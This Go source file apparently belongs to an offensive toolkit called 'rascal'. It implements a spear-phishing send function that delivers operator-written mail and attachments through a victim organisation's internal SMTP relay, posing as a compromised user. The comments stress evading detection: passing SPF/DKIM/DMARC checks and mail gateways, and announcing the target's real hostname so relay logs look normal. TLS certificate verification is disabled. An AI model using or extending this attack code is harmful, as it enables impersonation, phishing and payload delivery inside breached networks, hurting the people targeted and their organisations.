// Package mail provides an internal spear-phishing send primitive: it delivers a
// single, operator-authored message through the TARGET's own SMTP relay, using
// the compromised user's identity. There is no bundled SMTP server, no external
// domain and no C2 infrastructure — the mail rides the victim organisation's
// legitimate Exchange/relay, so SPF/DKIM/DMARC and the mail gateway all pass as
// for any other internal mail.
//
// This is a targeted POST-EXPLOITATION primitive, not a campaign engine: the
// caller passes explicitly named recipients. There is no recipient-list import,
// no CSV, no scheduling (Architecture principle P5 — operator-controlled blast
// radius). The rascal command layer (pkg/command) enforces the recipient cap.
package mail

import (
	"crypto/tls"
	"fmt"
	"io"
	"mime"
	"mime/multipart"
	"net/smtp"
	"net/textproto"
	"path/filepath"
	"strings"
	"time"
)

// Attachment is one file to attach to the message.
type Attachment struct {
	Name     string `json:"name"`
	Data     []byte `json:"data"`
	MimeType string `json:"mime_type,omitempty"`
}

// Message is a single outbound mail.
type Message struct {
	From        string            `json:"from"`
	To          []string          `json:"to"`
	CC          []string          `json:"cc,omitempty"`
	Subject     string            `json:"subject"`
	Body        string            `json:"body"`
	ContentType string            `json:"content_type,omitempty"` // "text/html" (default) or "text/plain"
	Attachments []Attachment      `json:"attachments,omitempty"`
	Headers     map[string]string `json:"headers,omitempty"` // extra headers (X-Mailer, Reply-To, …)
	// EHLOHost is the name announced in the SMTP EHLO. Announcing the target's
	// own hostname (rather than net/smtp's default "localhost") keeps the client
	// identity consistent with legitimate internal senders in the relay logs.
	EHLOHost string `json:"ehlo_host,omitempty"`
}

// recipients returns the full RCPT TO set (To + CC), de-duplicated, preserving
// order. The envelope recipients drive delivery; CC additionally shows in the
// header (see writeMessage).
func (m *Message) recipients() []string {
	seen := make(map[string]bool)
	out := make([]string, 0, len(m.To)+len(m.CC))
	for _, r := range append(append([]string{}, m.To...), m.CC...) {
		r = strings.TrimSpace(r)
		if r == "" || seen[strings.ToLower(r)] {
			continue
		}
		seen[strings.ToLower(r)] = true
		out = append(out, r)
	}
	return out
}

// Send delivers msg through relay. It uses no local SMTP server: it speaks SMTP
// to the target's internal relay exactly as a legitimate internal mail client
// would. STARTTLS is opportunistically negotiated when the relay offers it, and
// SMTP-AUTH is used only when relay.Auth is set (an internal port-25 relay is
// typically open to authenticated hosts on the LAN without per-message auth).
//
// now is injected for deterministic tests; pass time.Now in production (SendNow).
func Send(relay *Relay, msg *Message, now func() time.Time) error {
	if relay == nil {
		return fmt.Errorf("mail: nil relay")
	}
	if strings.TrimSpace(msg.From) == "" {
		return fmt.Errorf("mail: empty From (the compromised user's address)")
	}
	rcpts := msg.recipients()
	if len(rcpts) == 0 {
		return fmt.Errorf("mail: no recipients")
	}

	addr := fmt.Sprintf("%s:%d", relay.Host, relay.Port)
	c, err := smtp.Dial(addr)
	if err != nil {
		return fmt.Errorf("mail: smtp dial %s: %w", addr, err)
	}
	defer c.Close()

	// EHLO with the target's real hostname when known — a bare "localhost" EHLO
	// from an internal host is an anomaly a relay may log.
	ehlo := strings.TrimSpace(msg.EHLOHost)
	if ehlo == "" {
		ehlo = "localhost"
	}
	if err := c.Hello(ehlo); err != nil {
		return fmt.Errorf("mail: EHLO %s: %w", ehlo, err)
	}

	if ok, _ := c.Extension("STARTTLS"); ok {
		// The relay is internal; certificate validation against corporate PKI is
		// out of scope for a send primitive, so we do not verify the chain (this
		// is transport opportunism, not a trust decision). Honest rest-gap.
		if err := c.StartTLS(&tls.Config{ServerName: relay.Host, InsecureSkipVerify: true}); err != nil {
			return fmt.Errorf("mail: STARTTLS: %w", err)
		}
	}

	if relay.Auth != nil {
		if ok, _ := c.Extension("AUTH"); ok {
			if err := c.Auth(relay.Auth); err != nil {
				return fmt.Errorf("mail: AUTH: %w", err)
			}
		}
	}

	if err := c.Mail(addrOnly(msg.From)); err != nil {
		return fmt.Errorf("mail: MAIL FROM: %w", err)
	}
	for _, r := range rcpts {
		if err := c.Rcpt(addrOnly(r)); err != nil {
			return fmt.Errorf("mail: RCPT TO %s: %w", r, err)
		}
	}

	w, err := c.Data()
	if err != nil {
		return fmt.Errorf("mail: DATA: %w", err)
	}
	if now == nil {
		now = time.Now
	}
	if err := writeMessage(w, msg, now()); err != nil {
		w.Close()
		return fmt.Errorf("mail: write body: %w", err)
	}
	if err := w.Close(); err != nil {
		return fmt.Errorf("mail: close DATA: %w", err)
	}
	return c.Quit()
}

// SendNow is Send with the real clock.
func SendNow(relay *Relay, msg *Message) error { return Send(relay, msg, time.Now) }

// addrOnly strips a display-name form ("Max Mustermann <max@corp.de>") down to
// the bare address the SMTP envelope needs.
func addrOnly(a string) string {
	a = strings.TrimSpace(a)
	if i := strings.LastIndex(a, "<"); i >= 0 {
		if j := strings.Index(a[i:], ">"); j >= 0 {
			return strings.TrimSpace(a[i+1 : i+j])
		}
	}
	return a
}

// writeMessage renders the RFC 5322 message (headers + MIME body) into w. When
// there are attachments it emits a multipart/mixed body; otherwise a single
// part with the requested content type.
func writeMessage(w io.Writer, msg *Message, when time.Time) error {
	ct := msg.ContentType
	if ct == "" {
		ct = "text/html"
	}

	var b strings.Builder
	writeHeader := func(k, v string) {
		if strings.TrimSpace(v) == "" {
			return
		}
		b.WriteString(k)
		b.WriteString(": ")
		b.WriteString(v)
		b.WriteString("\r\n")
	}

	writeHeader("Date", when.Format(time.RFC1123Z))
	writeHeader("From", msg.From)
	writeHeader("To", strings.Join(msg.To, ", "))
	if len(msg.CC) > 0 {
		writeHeader("Cc", strings.Join(msg.CC, ", "))
	}
	writeHeader("Subject", encodeHeaderWord(msg.Subject))
	writeHeader("MIME-Version", "1.0")
	// Custom headers last so they cannot silently clobber the essentials above.
	for k, v := range msg.Headers {
		if isReservedHeader(k) {
			continue
		}
		writeHeader(k, v)
	}

	if len(msg.Attachments) == 0 {
		writeHeader("Content-Type", ct+"; charset=UTF-8")
		writeHeader("Content-Transfer-Encoding", "8bit")
		b.WriteString("\r\n")
		b.WriteString(msg.Body)
		_, err := w.Write([]byte(b.String()))
		return err
	}

	// multipart/mixed: body part + one part per attachment.
	mw := multipart.NewWriter(w)
	writeHeader("Content-Type", "multipart/mixed; boundary="+mw.Boundary())
	b.WriteString("\r\n")
	if _, err := w.Write([]byte(b.String())); err != nil {
		return err
	}

	bodyHdr := textproto.MIMEHeader{}
	bodyHdr.Set("Content-Type", ct+"; charset=UTF-8")
	bodyHdr.Set("Content-Transfer-Encoding", "8bit")
	bp, err := mw.CreatePart(bodyHdr)
	if err != nil {
		return err
	}
	if _, err := bp.Write([]byte(msg.Body)); err != nil {
		return err
	}

	for _, att := range msg.Attachments {
		mt := att.MimeType
		if mt == "" {
			mt = mime.TypeByExtension(filepath.Ext(att.Name))
			if mt == "" {
				mt = "application/octet-stream"
			}
		}
		ah := textproto.MIMEHeader{}
		ah.Set("Content-Type", mt)
		ah.Set("Content-Transfer-Encoding", "base64")
		ah.Set("Content-Disposition", fmt.Sprintf("attachment; filename=%q", att.Name))
		ap, err := mw.CreatePart(ah)
		if err != nil {
			return err
		}
		if err := writeBase64(ap, att.Data); err != nil {
			return err
		}
	}
	return mw.Close()
}

// isReservedHeader guards the structural headers writeMessage owns so a
// caller-supplied Headers map cannot corrupt the envelope framing.
func isReservedHeader(k string) bool {
	switch strings.ToLower(strings.TrimSpace(k)) {
	case "from", "to", "cc", "subject", "date", "mime-version",
		"content-type", "content-transfer-encoding":
		return true
	}
	return false
}
